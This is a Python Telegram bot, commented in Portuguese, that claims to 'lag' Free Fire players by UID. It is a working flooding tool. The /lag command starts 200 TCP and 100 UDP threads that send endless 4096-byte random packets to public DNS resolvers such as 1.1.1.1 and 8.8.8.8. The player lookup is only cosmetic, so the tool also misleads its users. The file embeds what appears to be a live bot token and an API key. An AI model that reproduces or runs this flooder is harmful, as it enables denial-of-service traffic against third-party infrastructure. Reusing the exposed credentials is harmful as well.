import asyncio
import aiohttp
import threading
import os
import random
import socket
import sys
import traceback
from typing import Dict, Optional, List, Tuple

# --- CONFIGURAÇÃO ---
BOT_TOKEN = "8500068168:AAHSQfVHLlYt7_Q4ASZND7X8Zyg-u0QLmoY"
API_BASE_URL = "https://freefireapi.cv/freefireinfo/bhau"
API_KEY = "macabro2:FFINFO:ISA"

# Config do Lag
LAG_START_DELAY = 30
TCP_THREADS = 200
UDP_THREADS = 100
PACKET_SIZE = 4096
TARGETS: List[Tuple[str, int]] = [
    ("1.1.1.1", 80), ("8.8.8.8", 53), ("9.9.9.9", 53),
    ("208.67.222.222", 53), ("1.0.0.1", 80), ("8.8.4.4", 53),
]

# Estado Global (Simplificado)
class LagState:
    def __init__(self):
        self.active = False
        self.stop_flag = threading.Event()
        self.threads: List[threading.Thread] = []
        self.target_uid: Optional[str] = None
        self.target_name: Optional[str] = None
        self.pending_task: Optional[asyncio.Task] = None

state = LagState()
http_session: Optional[aiohttp.ClientSession] = None

# --- ENGINE DE LAG (Otimizado) ---

def _tcp_worker():
    """
    Worker de TCP que mantém a conexão aberta e envia pacotes em loop.
    Evita o overhead de conectar/desconectar a cada pacote.
    """
    payload = os.urandom(PACKET_SIZE)
    while not state.stop_flag.is_set():
        try:
            host, port = random.choice(TARGETS)
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.settimeout(1)
                s.connect((host, port))
                # Loop interno para aproveitar a conexão aberta
                while not state.stop_flag.is_set():
                    s.sendall(payload)
        except Exception:
            # Em caso de erro de conexão, tenta o próximo alvo
            continue

def _udp_worker():
    """
    Worker de UDP. UDP não tem estado, mas mantemos o socket aberto
    para reutilizar o mesmo descriptor.
    """
    payload = os.urandom(PACKET_SIZE)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(1)
        while not state.stop_flag.is_set():
            try:
                host, port = random.choice(TARGETS)
                s.sendto(payload, (host, port))
            except Exception:
                pass

def start_lag():
    global state
    state.stop_flag.clear()
    state.threads = []
    
    # Inicia Threads TCP
    for _ in range(TCP_THREADS):
        t = threading.Thread(target=_tcp_worker, daemon=True)
        t.start()
        state.threads.append(t)
        
    # Inicia Threads UDP
    for _ in range(UDP_THREADS):
        t = threading.Thread(target=_udp_worker, daemon=True)
        t.start()
        state.threads.append(t)
        
    state.active = True
    print(f"[LAG] Iniciado: {len(state.threads)} threads ativas.")

def stop_lag():
    global state
    state.active = False
    state.stop_flag.set()
    
    # Espera brevemente para as threads terminarem o loop atual
    # (Daemon threads morrem com o processo, mas é bom ser limpo)
    for t in state.threads:
        t.join(timeout=1.0)
        
    state.threads.clear()
    print("[LAG] Parado.")

# --- HELPERS DE API ---

async def get_player_name(uid: str) -> str:
    """Busca o nome do jogador na API do FreeFire."""
    if not http_session:
        return f"Error (No Session)"
        
    params = {"uid": uid, "region": "BR", "key": API_KEY}
    try:
        async with http_session.get(API_BASE_URL, params=params, timeout=aiohttp.ClientTimeout(total=10)) as r:
            if r.status != 200:
                return f"Unknown ({uid})"
            data = await r.json(content_type=None)
            
            # Lógica robusta para extrair o nickname
            basic = data.get("basicInfo") or data.get("basic_info") or {}
            nick = basic.get("nickname") or basic.get("name")
            
            if nick and isinstance(nick, str) and nick.strip():
                return nick.strip()
                
            # Fallback para capitão ou raiz
            captain = data.get("captainBasicInfo") or {}
            nick = captain.get("nickname")
            if nick and isinstance(nick, str) and nick.strip():
                return nick.strip()
                
            for key in ["nickname", "name", "player_name", "ign"]:
                if key in data and isinstance(data[key], str) and data[key].strip():
                    return data[key].strip()
                    
            return f"Unknown ({uid})"
    except Exception as e:
        print(f"[API] Erro ao buscar UID {uid}: {e}")
        return f"Error ({uid})"

async def send_tg_message(chat_id: int, text: str):
    """Envia mensagem via API do Telegram."""
    if not http_session:
        return
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True}
    try:
        async with http_session.post(url, json=payload, timeout=aiohttp.ClientTimeout(total=10)) as r:
            if r.status != 200:
                err = await r.text()
                print(f"[TG] Send failed: {err[:200]}")
    except Exception as e:
        print(f"[TG] Send exception: {e}")

# --- LOGICA DO BOT ---

async def handle_update(update: dict):
    global state
    
    msg = update.get("message", {})
    if not msg: return
    
    text = msg.get("text", "").strip()
    chat_id = msg.get("chat", {}).get("id")
    
    if not text or not chat_id:
        return
        
    parts = text.split()
    cmd = parts[0].lower()
    
    if cmd == "/start":
        await send_tg_message(chat_id, 
            "🛡️ <b>FreeFire Lag Bot</b>\n\n"
            "Comandos:\n"
            "/lag &lt;UID&gt; - Inicia lag após 30s\n"
            "/stop - Para o lag atual\n"
            "/status - Mostra status")

    elif cmd == "/lag":
        if len(parts) < 2:
            await send_tg_message(chat_id, "Uso: /lag &lt;UID&gt;")
            return
        
        uid = parts[1]
        
        if state.active:
            await send_tg_message(chat_id, f"⚠️ Lag já ativo para <code>{state.target_name}</code>.")
            return
            
        if state.pending_task and not state.pending_task.done():
            await send_tg_message(chat_id, "⚠️ Um lag já está agendado.")
            return

        await send_tg_message(chat_id, f"⏳ Buscando dados do UID <code>{uid}</code>...")
        name = await get_player_name(uid)
        
        await send_tg_message(chat_id,
            f"✅ Jogador encontrado: <b>{name}</b>\n"
            f"🕒 Aguardando {LAG_START_DELAY}s para iniciar...")
            
        # Agendamento assíncrono
        async def schedule_lag():
            await asyncio.sleep(LAG_START_DELAY)
            start_lag()
            state.target_uid = uid
            state.target_name = name
            await send_tg_message(chat_id, f"🚀 <b>LAG ATIVO</b>\nJogador: {name}\nUID: {uid}")
            
        state.pending_task = asyncio.create_task(schedule_lag())

    elif cmd == "/stop":
        # Cancela pendente se houver
        if state.pending_task and not state.pending_task.done():
            state.pending_task.cancel()
            state.pending_task = None
            await send_tg_message(chat_id, "⏹️ Agendamento cancelado.")
            return
            
        if not state.active:
            await send_tg_message(chat_id, "Nenhum lag ativo.")
            return
            
        name = state.target_name
        stop_lag()
        state.target_uid = None
        state.target_name = None
        await send_tg_message(chat_id, f"⏹️ Lag parado.\nJogador: {name}")

    elif cmd == "/status":
        if state.active:
            status = f"🔴 <b>ATIVO</b>\nJogador: {state.target_name}\nUID: {state.target_uid}"
        elif state.pending_task and not state.pending_task.done():
            status = "🟡 <b>AGENDADO</b>"
        else:
            status = "🟢 <b>INATIVO</b>"
        await send_tg_message(chat_id, f"Status:\n{status}")

# --- MAIN LOOP ---

async def poll_updates():
    global http_session
    
    # Inicializa sessão única
    http_session = aiohttp.ClientSession()
    
    # Verifica token
    try:
        async with http_session.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getMe") as r:
            data = await r.json()
            if data.get("ok"):
                print(f"[BOT] Conectado como @{data['result']['username']}")
            else:
                print(f"[BOT] Token inválido: {data}")
                return
    except Exception as e:
        print(f"[BOT] Erro na conexão inicial: {e}")
        return

    print("[BOT] Iniciando polling...")
    offset = 0
    
    while True:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
            params = {"offset": offset, "timeout": 30}
            
            async with http_session.get(url, params=params, timeout=aiohttp.ClientTimeout(total=35)) as r:
                if r.status != 200:
                    await asyncio.sleep(5)
                    continue
                    
                data = await r.json()
                updates = data.get("result", [])
                
                for update in updates:
                    offset = update["update_id"] + 1
                    try:
                        await handle_update(update)
                    except Exception as e:
                        print(f"[BOT] Erro ao processar update: {e}")
                        traceback.print_exc()
                        
        except asyncio.CancelledError:
            break
        except Exception as e:
            print(f"[BOT] Poll error: {e}")
            await asyncio.sleep(5)

    # Limpeza
    if http_session:
        await http_session.close()
    print("[BOT] Encerrado.")

if __name__ == "__main__":
    try:
        asyncio.run(poll_updates())
    except KeyboardInterrupt:
        print("\n[BOT] Interrompido pelo usuário.")
        stop_lag() # Garante que as threads de lag morram limpas
